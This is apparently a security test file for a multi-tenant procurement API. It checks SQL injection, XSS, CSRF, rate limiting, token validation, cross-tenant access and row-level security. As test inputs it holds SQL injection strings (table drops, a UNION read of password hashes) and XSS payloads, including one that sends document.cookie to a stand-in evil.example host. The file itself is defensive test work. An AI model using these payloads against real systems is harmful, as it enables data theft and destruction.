import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { and, eq, sql } from "drizzle-orm";

process.env.PGLITE_DATA_DIR = "memory://";

import {
  ensureMigrated,
  resetDbSingletonForTests,
  withSystemDb,
  withTenantContext,
} from "@/server/db/client";
import { DEMO_PASSWORD, seedDatabase } from "@/server/db/seed";
import {
  auditLogs,
  budgets,
  departments,
  products,
  purchaseOrders,
  requisitions,
  rfqs,
  stockMovements,
  suppliers,
  tenants,
  users,
  warehouses,
} from "@/server/db/schema";
import { checkRateLimit, resetRateLimits } from "@/server/auth/rate-limit";
import { signSessionToken } from "@/server/auth/session";

// Route handlers
import { POST as loginPost } from "@/app/api/v1/auth/login/route";
import { GET as meGet } from "@/app/api/v1/auth/me/route";
import { GET as platformTenantsGet } from "@/app/api/v1/platform/tenants/route";
import { GET as platformMetricsGet } from "@/app/api/v1/platform/metrics/route";
import { GET as companySettingsGet } from "@/app/api/v1/settings/company/route";
import { GET as usersGet } from "@/app/api/v1/users/route";
import { GET as departmentsGet } from "@/app/api/v1/departments/route";
import { GET as budgetsGet } from "@/app/api/v1/budgets/route";
import {
  GET as requisitionsGet,
  POST as requisitionsPost,
} from "@/app/api/v1/requisitions/route";
import {
  GET as requisitionByIdGet,
  PATCH as requisitionByIdPatch,
} from "@/app/api/v1/requisitions/[id]/route";
import { POST as requisitionSubmitPost } from "@/app/api/v1/requisitions/[id]/submit/route";
import { GET as approvalsInboxGet } from "@/app/api/v1/approvals/inbox/route";
import { POST as approvalStepDecidePost } from "@/app/api/v1/approvals/[stepId]/decide/route";
import { GET as suppliersGet } from "@/app/api/v1/suppliers/route";
import { GET as supplierByIdGet } from "@/app/api/v1/suppliers/[id]/route";
import { GET as rfqsGet, POST as rfqsPost } from "@/app/api/v1/rfqs/route";
import { GET as rfqByIdGet } from "@/app/api/v1/rfqs/[id]/route";
import { GET as purchaseOrdersGet } from "@/app/api/v1/purchase-orders/route";
import { GET as purchaseOrderByIdGet } from "@/app/api/v1/purchase-orders/[id]/route";
import { GET as grnsGet } from "@/app/api/v1/grns/route";
import { GET as inventoryBalancesGet } from "@/app/api/v1/inventory/balances/route";
import { GET as inventoryLedgerGet } from "@/app/api/v1/inventory/ledger/route";
import { GET as invoicesGet } from "@/app/api/v1/invoices/route";
import { POST as invoiceOcrExtractPost } from "@/app/api/v1/invoices/ocr-extract/route";
import { GET as analyticsOverviewGet } from "@/app/api/v1/analytics/overview/route";
import { GET as analyticsExcelGet } from "@/app/api/v1/analytics/export/excel/route";
import { GET as analyticsPdfGet } from "@/app/api/v1/analytics/export/pdf/route";
import { POST as copilotQueryPost } from "@/app/api/v1/copilot/query/route";
import { GET as notificationsGet } from "@/app/api/v1/notifications/route";
import { GET as auditLogsGet } from "@/app/api/v1/audit-logs/route";

function jsonReq(
  url: string,
  method: string,
  body?: unknown,
  headers: Record<string, string> = {}
): Request {
  return new Request(url, {
    method,
    headers: {
      ...(body !== undefined ? { "content-type": "application/json" } : {}),
      ...headers,
    },
    ...(body !== undefined ? { body: JSON.stringify(body) } : {}),
  });
}

function authHeader(token: string): Record<string, string> {
  return { authorization: `Bearer ${token}` };
}

function idCtx(id: string) {
  return { params: Promise.resolve({ id }) };
}

function stepCtx(stepId: string) {
  return { params: Promise.resolve({ stepId }) };
}

async function loginAs(email: string, password = DEMO_PASSWORD): Promise<{
  token: string;
  userId: string;
}> {
  const res = await loginPost(
    jsonReq("http://localhost/api/v1/auth/login", "POST", { email, password })
  );
  const payload = await res.json();
  expect(res.status).toBe(200);
  expect(payload.success).toBe(true);
  return {
    token: payload.data.token as string,
    userId: payload.data.user.userId as string,
  };
}

describe("Phase 5: Security, OWASP Hardening & PostgreSQL RLS Verification", () => {
  let alphaTenantId = "";
  let betaTenantId = "";
  let alphaOpsDeptId = "";
  let alphaWh1Id = "";
  let alphaSteelProductId = "";
  let alphaSup1Id = "";
  let alphaSup2Id = "";

  let alphaAdminToken = "";
  let alphaBuyerToken = "";
  let alphaBuyerUserId = "";
  let alphaDeptMgrToken = "";
  let alphaProcMgrToken = "";
  let alphaFinanceToken = "";
  let betaAdminToken = "";
  let betaBuyerToken = "";

  let alphaPrId = "";
  let alphaRfqId = "";

  beforeAll(async () => {
    await resetDbSingletonForTests();
    await ensureMigrated();
    await seedDatabase();

    await withSystemDb(async (db) => {
      const [alpha] = await db.select().from(tenants).where(eq(tenants.slug, "alphacorp"));
      const [beta] = await db.select().from(tenants).where(eq(tenants.slug, "betaindustries"));
      alphaTenantId = alpha.id;
      betaTenantId = beta.id;

      const [opsDept] = await db
        .select()
        .from(departments)
        .where(and(eq(departments.tenantId, alphaTenantId), eq(departments.code, "OPS")));
      alphaOpsDeptId = opsDept.id;

      const [wh1] = await db
        .select()
        .from(warehouses)
        .where(and(eq(warehouses.tenantId, alphaTenantId), eq(warehouses.code, "WH-MUM-01")));
      alphaWh1Id = wh1.id;

      const [steel] = await db
        .select()
        .from(products)
        .where(and(eq(products.tenantId, alphaTenantId), eq(products.sku, "ALP-STL-001")));
      alphaSteelProductId = steel.id;

      const alphaSuppliers = await db
        .select()
        .from(suppliers)
        .where(eq(suppliers.tenantId, alphaTenantId));
      alphaSup1Id = alphaSuppliers.find((s) => s.email === "supplier1@alphacorp.demo")!.id;
      alphaSup2Id = alphaSuppliers.find((s) => s.email === "supplier2@alphacorp.demo")!.id;
    });

    resetRateLimits();
    alphaAdminToken = (await loginAs("admin@alphacorp.demo")).token;
    const buyerLogin = await loginAs("buyer@alphacorp.demo");
    alphaBuyerToken = buyerLogin.token;
    alphaBuyerUserId = buyerLogin.userId;
    alphaDeptMgrToken = (await loginAs("deptmgr@alphacorp.demo")).token;
    alphaProcMgrToken = (await loginAs("procurement@alphacorp.demo")).token;
    alphaFinanceToken = (await loginAs("finance@alphacorp.demo")).token;
    betaAdminToken = (await loginAs("admin@betaindustries.demo")).token;
    betaBuyerToken = (await loginAs("buyer@betaindustries.demo")).token;

    // Seed an AlphaCorp PR & RFQ for IDOR and SQLi verification
    const prRes = await requisitionsPost(
      jsonReq(
        "http://localhost/api/v1/requisitions",
        "POST",
        {
          title: "Security Baseline PR AlphaCorp",
          departmentId: alphaOpsDeptId,
          warehouseId: alphaWh1Id,
          justification: "Security and RLS baseline fixture",
          requiredDeliveryDate: "2026-12-30",
          currency: "INR",
          items: [
            {
              productId: alphaSteelProductId,
              quantity: 5,
              estimatedUnitPrice: 4500,
            },
          ],
        },
        authHeader(alphaBuyerToken)
      )
    );
    expect(prRes.status).toBe(201);
    alphaPrId = (await prRes.json()).data.id;

    const subRes = await requisitionSubmitPost(
      jsonReq(
        `http://localhost/api/v1/requisitions/${alphaPrId}/submit`,
        "POST",
        undefined,
        authHeader(alphaBuyerToken)
      ),
      idCtx(alphaPrId)
    );
    expect(subRes.status).toBe(200);
    const stepId: string = (await subRes.json()).data.approvalSteps[0].id;

    expect(
      (
        await approvalStepDecidePost(
          jsonReq(
            `http://localhost/api/v1/approvals/${stepId}/decide`,
            "POST",
            { decision: "APPROVED" },
            authHeader(alphaDeptMgrToken)
          ),
          stepCtx(stepId)
        )
      ).status
    ).toBe(200);

    const rfqRes = await rfqsPost(
      jsonReq(
        "http://localhost/api/v1/rfqs",
        "POST",
        {
          requisitionId: alphaPrId,
          title: "Security Baseline RFQ AlphaCorp",
          submissionDeadline: "2027-12-20T18:00:00.000Z",
          supplierIds: [alphaSup1Id],
        },
        authHeader(alphaProcMgrToken)
      )
    );
    expect(rfqRes.status).toBe(201);
    alphaRfqId = (await rfqRes.json()).data.id;
  });

  beforeEach(() => {
    resetRateLimits();
  });

  afterAll(async () => {
    await resetDbSingletonForTests();
  });

  describe("1. SQL Injection Prevention (Parameterized Queries & Input Validation)", () => {
    it("neutralizes SQL injection payloads in login, search, and filter parameters without DB errors or leaks", async () => {
      // Login SQLi attempts
      const sqliEmailRes = await loginPost(
        jsonReq("http://localhost/api/v1/auth/login", "POST", {
          email: "' OR '1'='1",
          password: "' OR '1'='1",
        })
      );
      expect(sqliEmailRes.status).toBe(400);

      const sqliPasswordRes = await loginPost(
        jsonReq("http://localhost/api/v1/auth/login", "POST", {
          email: "admin@alphacorp.demo",
          password: "'; DROP TABLE users; --",
        })
      );
      expect(sqliPasswordRes.status).toBe(401);
      expect((await sqliPasswordRes.json()).error.code).toBe("UNAUTHORIZED");

      const sqliTenantRes = await loginPost(
        jsonReq("http://localhost/api/v1/auth/login", "POST", {
          email: "admin@alphacorp.demo",
          password: DEMO_PASSWORD,
          tenantSlug: "alphacorp' OR '1'='1",
        })
      );
      expect(sqliTenantRes.status).toBe(403);

      // Search & query parameter SQLi attempts
      const sqliStrings = [
        "' OR '1'='1",
        "'; DROP TABLE users; --",
        "1' UNION ALL SELECT id::text, email, password_hash FROM users --",
        "%'; DELETE FROM audit_logs; --",
      ];

      for (const payload of sqliStrings) {
        const encoded = encodeURIComponent(payload);

        const reqRes = await requisitionsGet(
          jsonReq(
            `http://localhost/api/v1/requisitions?search=${encoded}`,
            "GET",
            undefined,
            authHeader(alphaAdminToken)
          )
        );
        expect(reqRes.status).toBe(200);
        expect((await reqRes.json()).data).toEqual([]);

        const supRes = await suppliersGet(
          jsonReq(
            `http://localhost/api/v1/suppliers?search=${encoded}`,
            "GET",
            undefined,
            authHeader(alphaAdminToken)
          )
        );
        expect(supRes.status).toBe(200);
        expect((await supRes.json()).data).toEqual([]);

        const invRes = await invoicesGet(
          jsonReq(
            `http://localhost/api/v1/invoices?search=${encoded}`,
            "GET",
            undefined,
            authHeader(alphaFinanceToken)
          )
        );
        expect(invRes.status).toBe(200);
        expect((await invRes.json()).data).toEqual([]);

        const ledgerRes = await inventoryLedgerGet(
          jsonReq(
            `http://localhost/api/v1/inventory/ledger?search=${encoded}`,
            "GET",
            undefined,
            authHeader(alphaAdminToken)
          )
        );
        expect(ledgerRes.status).toBe(200);
        expect((await ledgerRes.json()).data).toEqual([]);

        const auditRes = await auditLogsGet(
          jsonReq(
            `http://localhost/api/v1/audit-logs?search=${encoded}`,
            "GET",
            undefined,
            authHeader(alphaAdminToken)
          )
        );
        expect(auditRes.status).toBe(200);
        expect((await auditRes.json()).data).toEqual([]);
      }

      // UUID parameter SQLi rejected with 400 VALIDATION_ERROR
      const badAnalyticsRes = await analyticsOverviewGet(
        jsonReq(
          `http://localhost/api/v1/analytics/overview?departmentId=${encodeURIComponent("' OR 1=1--")}`,
          "GET",
          undefined,
          authHeader(alphaAdminToken)
        )
      );
      expect(badAnalyticsRes.status).toBe(400);
      expect((await badAnalyticsRes.json()).error.code).toBe("VALIDATION_ERROR");

      // Confirm database tables remain intact
      await withSystemDb(async (db) => {
        const allUsers = await db.select({ id: users.id }).from(users);
        expect(allUsers.length).toBeGreaterThanOrEqual(10);
        const allTenants = await db.select({ id: tenants.id }).from(tenants);
        expect(allTenants.length).toBeGreaterThanOrEqual(2);
      });
    });
  });

  describe("2. XSS Sanitization & Copilot Prompt Security", () => {
    it("strips <script>, event handlers, and javascript: URIs in POST /api/v1/invoices/ocr-extract", async () => {
      const xssInvoice = [
        `<script>alert("xss-1")</script>`,
        `<img src=x onerror="fetch('https://evil.example?c='+document.cookie)">`,
        `Invoice No: XSS-SAFE-2026-01`,
        `Invoice Date: 2026-12-05`,
        `1 | Steel Sheet <script>evil()</script> javascript:alert(1) | 10 | 4500.00 | 18%`,
        `Total Amount: INR 53,100.00`,
      ].join("\n");

      const res = await invoiceOcrExtractPost(
        jsonReq(
          "http://localhost/api/v1/invoices/ocr-extract",
          "POST",
          {
            rawText: xssInvoice,
            fileName: `invoice<script>alert(1)</script>.txt`,
          },
          authHeader(alphaFinanceToken)
        )
      );
      expect(res.status).toBe(200);
      const body = await res.json();
      expect(body.success).toBe(true);
      expect(body.data.sanitizedText).not.toMatch(/<script/i);
      expect(body.data.sanitizedText).not.toMatch(/onerror\s*=/i);
      expect(body.data.sanitizedText).not.toMatch(/javascript\s*:/i);
      expect(body.data.fileName).not.toMatch(/<script/i);
      expect(body.data.items[0].description).not.toMatch(/<script/i);
      expect(body.data.items[0].description).not.toMatch(/javascript\s*:/i);
    });

    it("blocks XSS <script>, <iframe>, and javascript: payloads in POST /api/v1/copilot/query", async () => {
      const xssPrompts = [
        `<script>alert('xss')</script> show top suppliers`,
        `<iframe src="https://evil.example/payload"></iframe>`,
        `javascript:alert(document.cookie)`,
      ];

      for (const prompt of xssPrompts) {
        const res = await copilotQueryPost(
          jsonReq(
            "http://localhost/api/v1/copilot/query",
            "POST",
            { query: prompt },
            authHeader(alphaAdminToken)
          )
        );
        expect(res.status).toBe(200);
        const data = (await res.json()).data;
        expect(data.blocked).toBe(true);
        expect(data.reason).toBe("SECURITY_POLICY_VIOLATION");
        expect(data.intent).toBe("SECURITY_BLOCKED");
        expect(data.canExecuteActions).toBe(false);
        expect(data.rows).toEqual([]);
      }
    });
  });

  describe("3. CSRF Protection on Cookie-Authenticated Mutations", () => {
    const validPrBody = () => ({
      title: "CSRF Guard Verification PR",
      departmentId: alphaOpsDeptId,
      warehouseId: alphaWh1Id,
      justification: "Testing CSRF origin and token validation",
      requiredDeliveryDate: "2026-12-30",
      currency: "INR",
      items: [
        {
          productId: alphaSteelProductId,
          quantity: 1,
          estimatedUnitPrice: 4500,
        },
      ],
    });

    it("rejects cookie-authenticated POST /api/v1/requisitions with mismatched Origin (403)", async () => {
      const res = await requisitionsPost(
        jsonReq("http://localhost/api/v1/requisitions", "POST", validPrBody(), {
          cookie: `pf_session=${alphaBuyerToken}`,
          origin: "https://evil.example",
        })
      );
      expect(res.status).toBe(403);
      const body = await res.json();
      expect(body.success).toBe(false);
      expect(body.error.code).toBe("FORBIDDEN");
      expect(body.error.message).toContain("Origin mismatch");
    });

    it("rejects cookie-authenticated mutation with Origin: null, mismatched Referer, or mismatched x-csrf-token", async () => {
      const nullOriginRes = await requisitionsPost(
        jsonReq("http://localhost/api/v1/requisitions", "POST", validPrBody(), {
          cookie: `pf_session=${alphaBuyerToken}`,
          origin: "null",
        })
      );
      expect(nullOriginRes.status).toBe(403);
      expect((await nullOriginRes.json()).error.code).toBe("FORBIDDEN");

      const badRefererRes = await requisitionsPost(
        jsonReq("http://localhost/api/v1/requisitions", "POST", validPrBody(), {
          cookie: `pf_session=${alphaBuyerToken}`,
          referer: "https://evil.example/csrf-form",
        })
      );
      expect(badRefererRes.status).toBe(403);
      expect((await badRefererRes.json()).error.message).toContain("Referer mismatch");

      const badTokenRes = await requisitionsPost(
        jsonReq("http://localhost/api/v1/requisitions", "POST", validPrBody(), {
          cookie: `pf_session=${alphaBuyerToken}; pf_csrf=csrf-secret-123`,
          origin: "http://localhost",
          "x-csrf-token": "wrong-token",
        })
      );
      expect(badTokenRes.status).toBe(403);
      expect((await badTokenRes.json()).error.message).toContain("token mismatch");
    });

    it("permits cookie-authenticated mutation with matching Origin and x-csrf-token", async () => {
      const okRes = await requisitionsPost(
        jsonReq("http://localhost/api/v1/requisitions", "POST", validPrBody(), {
          cookie: `pf_session=${alphaBuyerToken}; pf_csrf=csrf-secret-123`,
          origin: "http://localhost",
          "x-csrf-token": "csrf-secret-123",
        })
      );
      expect(okRes.status).toBe(201);
      expect((await okRes.json()).success).toBe(true);
    });
  });

  describe("4. Rate Limiting & Reset Verification", () => {
    it("enforces sliding window checkRateLimit and resets cleanly via resetRateLimits()", () => {
      const key = "security-test:sliding-window";
      expect(checkRateLimit(key, 3, 60_000).allowed).toBe(true);
      expect(checkRateLimit(key, 3, 60_000).allowed).toBe(true);
      const third = checkRateLimit(key, 3, 60_000);
      expect(third.allowed).toBe(true);
      expect(third.remaining).toBe(0);

      const fourth = checkRateLimit(key, 3, 60_000);
      expect(fourth.allowed).toBe(false);
      expect(fourth.remaining).toBe(0);
      expect(fourth.retryAfterSeconds).toBeGreaterThanOrEqual(1);

      resetRateLimits();
      expect(checkRateLimit(key, 3, 60_000).allowed).toBe(true);
    });

    it("triggers 429 RATE_LIMITED on POST /api/v1/auth/login after exceeding 10 attempts, then resets", async () => {
      const headers = { "x-forwarded-for": "198.51.100.77" };
      for (let i = 0; i < 10; i++) {
        const attempt = await loginPost(
          jsonReq(
            "http://localhost/api/v1/auth/login",
            "POST",
            { email: "buyer@alphacorp.demo", password: "WrongPassword!" },
            headers
          )
        );
        expect(attempt.status).toBe(401);
      }

      // 11th attempt within window must be rate limited (429)
      const limitedRes = await loginPost(
        jsonReq(
          "http://localhost/api/v1/auth/login",
          "POST",
          { email: "buyer@alphacorp.demo", password: DEMO_PASSWORD },
          headers
        )
      );
      expect(limitedRes.status).toBe(429);
      const limitedBody = await limitedRes.json();
      expect(limitedBody.success).toBe(false);
      expect(limitedBody.error.code).toBe("RATE_LIMITED");

      resetRateLimits();

      const recoveredRes = await loginPost(
        jsonReq(
          "http://localhost/api/v1/auth/login",
          "POST",
          { email: "buyer@alphacorp.demo", password: DEMO_PASSWORD },
          headers
        )
      );
      expect(recoveredRes.status).toBe(200);
    });
  });

  describe("5. Unauthenticated Access (401 UNAUTHORIZED) & Token Validation", () => {
    it("returns 401 UNAUTHORIZED across all protected route groups when unauthenticated", async () => {
      const responses = await Promise.all([
        meGet(jsonReq("http://localhost/api/v1/auth/me", "GET")),
        platformTenantsGet(jsonReq("http://localhost/api/v1/platform/tenants", "GET")),
        platformMetricsGet(jsonReq("http://localhost/api/v1/platform/metrics", "GET")),
        companySettingsGet(jsonReq("http://localhost/api/v1/settings/company", "GET")),
        usersGet(jsonReq("http://localhost/api/v1/users", "GET")),
        departmentsGet(jsonReq("http://localhost/api/v1/departments", "GET")),
        budgetsGet(jsonReq("http://localhost/api/v1/budgets", "GET")),
        requisitionsGet(jsonReq("http://localhost/api/v1/requisitions", "GET")),
        requisitionsPost(jsonReq("http://localhost/api/v1/requisitions", "POST", {})),
        approvalsInboxGet(jsonReq("http://localhost/api/v1/approvals/inbox", "GET")),
        suppliersGet(jsonReq("http://localhost/api/v1/suppliers", "GET")),
        rfqsGet(jsonReq("http://localhost/api/v1/rfqs", "GET")),
        purchaseOrdersGet(jsonReq("http://localhost/api/v1/purchase-orders", "GET")),
        grnsGet(jsonReq("http://localhost/api/v1/grns", "GET")),
        inventoryBalancesGet(jsonReq("http://localhost/api/v1/inventory/balances", "GET")),
        invoicesGet(jsonReq("http://localhost/api/v1/invoices", "GET")),
        invoiceOcrExtractPost(
          jsonReq("http://localhost/api/v1/invoices/ocr-extract", "POST", { rawText: "test" })
        ),
        analyticsOverviewGet(jsonReq("http://localhost/api/v1/analytics/overview", "GET")),
        analyticsExcelGet(jsonReq("http://localhost/api/v1/analytics/export/excel", "GET")),
        analyticsPdfGet(jsonReq("http://localhost/api/v1/analytics/export/pdf", "GET")),
        copilotQueryPost(
          jsonReq("http://localhost/api/v1/copilot/query", "POST", { query: "top suppliers" })
        ),
        notificationsGet(jsonReq("http://localhost/api/v1/notifications", "GET")),
        auditLogsGet(jsonReq("http://localhost/api/v1/audit-logs", "GET")),
      ]);

      for (const res of responses) {
        expect(res.status).toBe(401);
        const body = await res.json();
        expect(body.success).toBe(false);
        expect(body.error.code).toBe("UNAUTHORIZED");
      }
    });

    it("rejects tampered and expired JWT Bearer tokens with 401", async () => {
      const tamperedRes = await meGet(
        jsonReq("http://localhost/api/v1/auth/me", "GET", undefined, {
          authorization: "Bearer tampered.jwt.signature",
        })
      );
      expect(tamperedRes.status).toBe(401);
      expect((await tamperedRes.json()).error.code).toBe("UNAUTHORIZED");

      const expiredToken = await signSessionToken(
        {
          userId: alphaBuyerUserId,
          email: "buyer@alphacorp.demo",
          tenantId: alphaTenantId,
          role: "PURCHASE_EXECUTIVE",
          isSuperAdmin: false,
        },
        -30
      );
      const expiredRes = await meGet(
        jsonReq("http://localhost/api/v1/auth/me", "GET", undefined, authHeader(expiredToken))
      );
      expect(expiredRes.status).toBe(401);
      expect((await expiredRes.json()).error.code).toBe("SESSION_EXPIRED");
    });
  });

  describe("6. Cross-Tenant IDOR, Tenant Spoofing & PostgreSQL RLS Enforcement", () => {
    it("blocks cross-tenant IDOR lookups/mutations (404), tenant header/query spoofing (403), and non-SuperAdmin platform access (403)", async () => {
      // BetaAdmin direct IDOR on AlphaCorp PR, RFQ, Supplier -> 404
      const idorPrGet = await requisitionByIdGet(
        jsonReq(
          `http://localhost/api/v1/requisitions/${alphaPrId}`,
          "GET",
          undefined,
          authHeader(betaAdminToken)
        ),
        idCtx(alphaPrId)
      );
      expect(idorPrGet.status).toBe(404);

      const idorPrPatch = await requisitionByIdPatch(
        jsonReq(
          `http://localhost/api/v1/requisitions/${alphaPrId}`,
          "PATCH",
          { title: "IDOR Hijack Attempt" },
          authHeader(betaAdminToken)
        ),
        idCtx(alphaPrId)
      );
      expect(idorPrPatch.status).toBe(404);

      const idorRfqGet = await rfqByIdGet(
        jsonReq(
          `http://localhost/api/v1/rfqs/${alphaRfqId}`,
          "GET",
          undefined,
          authHeader(betaAdminToken)
        ),
        idCtx(alphaRfqId)
      );
      expect(idorRfqGet.status).toBe(404);

      const idorSupGet = await supplierByIdGet(
        jsonReq(
          `http://localhost/api/v1/suppliers/${alphaSup1Id}`,
          "GET",
          undefined,
          authHeader(betaAdminToken)
        ),
        idCtx(alphaSup1Id)
      );
      expect(idorSupGet.status).toBe(404);

      const idorPoGet = await purchaseOrderByIdGet(
        jsonReq(
          `http://localhost/api/v1/purchase-orders/${alphaPrId}`,
          "GET",
          undefined,
          authHeader(betaAdminToken)
        ),
        idCtx(alphaPrId)
      );
      expect(idorPoGet.status).toBe(404);

      // Cross-tenant x-tenant-id header & ?tenantId= query spoofing -> 403 FORBIDDEN_TENANT_ACCESS
      const spoofHeaderRes = await requisitionsGet(
        jsonReq("http://localhost/api/v1/requisitions", "GET", undefined, {
          ...authHeader(betaBuyerToken),
          "x-tenant-id": alphaTenantId,
        })
      );
      expect(spoofHeaderRes.status).toBe(403);
      expect((await spoofHeaderRes.json()).error.code).toBe("FORBIDDEN_TENANT_ACCESS");

      const spoofQueryRes = await suppliersGet(
        jsonReq(
          `http://localhost/api/v1/suppliers?tenantId=${alphaTenantId}`,
          "GET",
          undefined,
          authHeader(betaBuyerToken)
        )
      );
      expect(spoofQueryRes.status).toBe(403);
      expect((await spoofQueryRes.json()).error.code).toBe("FORBIDDEN_TENANT_ACCESS");

      // Company Admin cannot access Super Admin platform endpoints -> 403
      const platformRes = await platformTenantsGet(
        jsonReq(
          "http://localhost/api/v1/platform/tenants",
          "GET",
          undefined,
          authHeader(alphaAdminToken)
        )
      );
      expect(platformRes.status).toBe(403);
      expect((await platformRes.json()).error.code).toBe("FORBIDDEN");
    });

    it("enforces PostgreSQL RLS isolation (BetaIndustries context sees 0 AlphaCorp rows & cannot write into AlphaCorp)", async () => {
      await withTenantContext({ tenantId: betaTenantId, role: "COMPANY_ADMIN" }, async (tx) => {
        expect(
          await tx.select().from(departments).where(eq(departments.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(products).where(eq(products.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(warehouses).where(eq(warehouses.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(suppliers).where(eq(suppliers.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(budgets).where(eq(budgets.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(requisitions).where(eq(requisitions.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(rfqs).where(eq(rfqs.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(purchaseOrders).where(eq(purchaseOrders.tenantId, alphaTenantId))
        ).toHaveLength(0);
        expect(
          await tx.select().from(auditLogs).where(eq(auditLogs.tenantId, alphaTenantId))
        ).toHaveLength(0);
      });

      // RLS WITH CHECK must reject inserting an AlphaCorp row while in BetaIndustries context
      await expect(
        withTenantContext({ tenantId: betaTenantId, role: "COMPANY_ADMIN" }, async (tx) => {
          await tx.insert(departments).values({
            tenantId: alphaTenantId,
            code: "RLS-BREACH",
            name: "Unauthorized Cross-Tenant Dept",
          });
        })
      ).rejects.toThrow(/row-level security/i);
    });

    it("enforces restrictive SUPPLIER RLS self-scoping and append-only triggers on audit_logs & stock_movements", async () => {
      await withTenantContext(
        {
          tenantId: alphaTenantId,
          role: "SUPPLIER",
          supplierId: alphaSup1Id,
        },
        async (tx) => {
          const visibleSuppliers = await tx.select().from(suppliers);
          expect(visibleSuppliers.every((s) => s.id === alphaSup1Id)).toBe(true);
          expect(visibleSuppliers.some((s) => s.id === alphaSup2Id)).toBe(false);
        }
      );

      // Append-only triggers prevent UPDATE and DELETE on audit_logs & stock_movements
      await expect(
        withSystemDb(async (db) => {
          await db.execute(
            sql`UPDATE audit_logs SET action = 'TAMPERED' WHERE tenant_id = ${alphaTenantId}::uuid`
          );
        })
      ).rejects.toThrow(/append-only/i);

      await expect(
        withSystemDb(async (db) => {
          await db.execute(
            sql`DELETE FROM audit_logs WHERE tenant_id = ${alphaTenantId}::uuid`
          );
        })
      ).rejects.toThrow(/append-only/i);

      // Seed one stock movement row so row-level BEFORE UPDATE/DELETE trigger fires
      await withTenantContext(
        { tenantId: alphaTenantId, role: "WAREHOUSE_MANAGER" },
        async (tx) => {
          await tx.insert(stockMovements).values({
            tenantId: alphaTenantId,
            warehouseId: alphaWh1Id,
            productId: alphaSteelProductId,
            movementType: "ADJUSTMENT_IN",
            quantityDelta: "5.0000",
            unitCost: "4500.0000",
            totalValueDelta: "22500.0000",
            balanceAfter: "5.0000",
            referenceType: "ADJUSTMENT",
            referenceId: alphaWh1Id,
            reason: "Security immutability test seed",
            createdBy: alphaBuyerUserId,
          });
        }
      );

      await expect(
        withSystemDb(async (db) => {
          await db.execute(
            sql`UPDATE stock_movements SET quantity_delta = '99.0000' WHERE tenant_id = ${alphaTenantId}::uuid`
          );
        })
      ).rejects.toThrow(/append-only/i);

      await expect(
        withSystemDb(async (db) => {
          await db.execute(
            sql`DELETE FROM stock_movements WHERE tenant_id = ${alphaTenantId}::uuid`
          );
        })
      ).rejects.toThrow(/append-only/i);
    });
  });
});
